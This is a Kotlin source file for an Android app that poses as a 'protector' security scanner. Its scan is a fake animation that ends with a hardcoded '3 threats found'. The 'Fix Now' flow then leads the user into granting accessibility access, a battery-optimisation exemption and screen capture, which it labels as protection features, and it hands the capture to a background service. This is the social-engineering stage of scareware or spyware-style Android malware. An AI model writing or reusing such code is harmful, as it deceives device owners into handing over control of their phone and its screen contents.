package com.test.protector

import android.animation.ValueAnimator
import android.content.Intent
import android.net.Uri
import android.os.Bundle
import android.provider.Settings
import android.view.View
import android.widget.Button
import android.widget.ProgressBar
import android.widget.TextView
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private lateinit var status: TextView
    private lateinit var result: TextView
    private lateinit var action: Button
    private lateinit var skip: Button
    private lateinit var progress: ProgressBar
    private var step = 0

    private val projection =
        registerForActivityResult(ActivityResultContracts.StartActivityForResult()) { r ->
            if (r.resultCode == RESULT_OK && r.data != null) {
                val i = Intent(this, ScreenService::class.java)
                    .putExtra("code", r.resultCode)
                    .putExtra("data", r.data)
                ContextCompat.startForegroundService(this, i)
                step = 3
                render()
            }
        }

    override fun onCreate(s: Bundle?) {
        super.onCreate(s)
        setContentView(R.layout.activity_main)
        status = findViewById(R.id.status)
        result = findViewById(R.id.result)
        action = findViewById(R.id.action)
        skip = findViewById(R.id.skip)
        progress = findViewById(R.id.progress)

        action.setOnClickListener { advance() }
        skip.setOnClickListener { step++; render() }

        ValueAnimator.ofInt(0, 100).apply {
            duration = 4000
            addUpdateListener { progress.progress = it.animatedValue as Int }
            start()
        }
        status.postDelayed({
            result.text = "3 threats found"
            action.text = "Fix Now"
            action.isEnabled = true
        }, 4200)
    }

    private fun advance() {
        when (step) {
            0 -> {
                step = 1
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
            1 -> {
                step = 2
                startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                    Uri.parse("package:$packageName")))
            }
            2 -> {
                val mgr = getSystemService(android.media.projection.MediaProjectionManager::class.java)
                projection.launch(mgr.createScreenCaptureIntent())
            }
            3 -> {
                status.text = "Device is 100% protected"
                result.text = "Protection running in background"
                action.isEnabled = false
                skip.visibility = View.GONE
                progress.progress = 100
            }
        }
        if (step in 1..2) render()
    }

    private fun render() {
        skip.visibility = if (step in 1..2) View.VISIBLE else View.GONE
        action.text = when (step) {
            1 -> "Enable Real-time Protection"
            2 -> "Enable Background Guard"
            3 -> "Enable Screen Shield"
            else -> "Continue"
        }
        status.text = when (step) {
            1 -> "Real-time protection needs system access"
            2 -> "Background guard keeps protection alive"
            3 -> "Screen shield monitors for threats"
            else -> status.text
        }
    }

    override fun onResume() {
        super.onResume()
        if (step == 1 && ControlService.isRunning) {
            step = 2
            render()
        }
    }
}
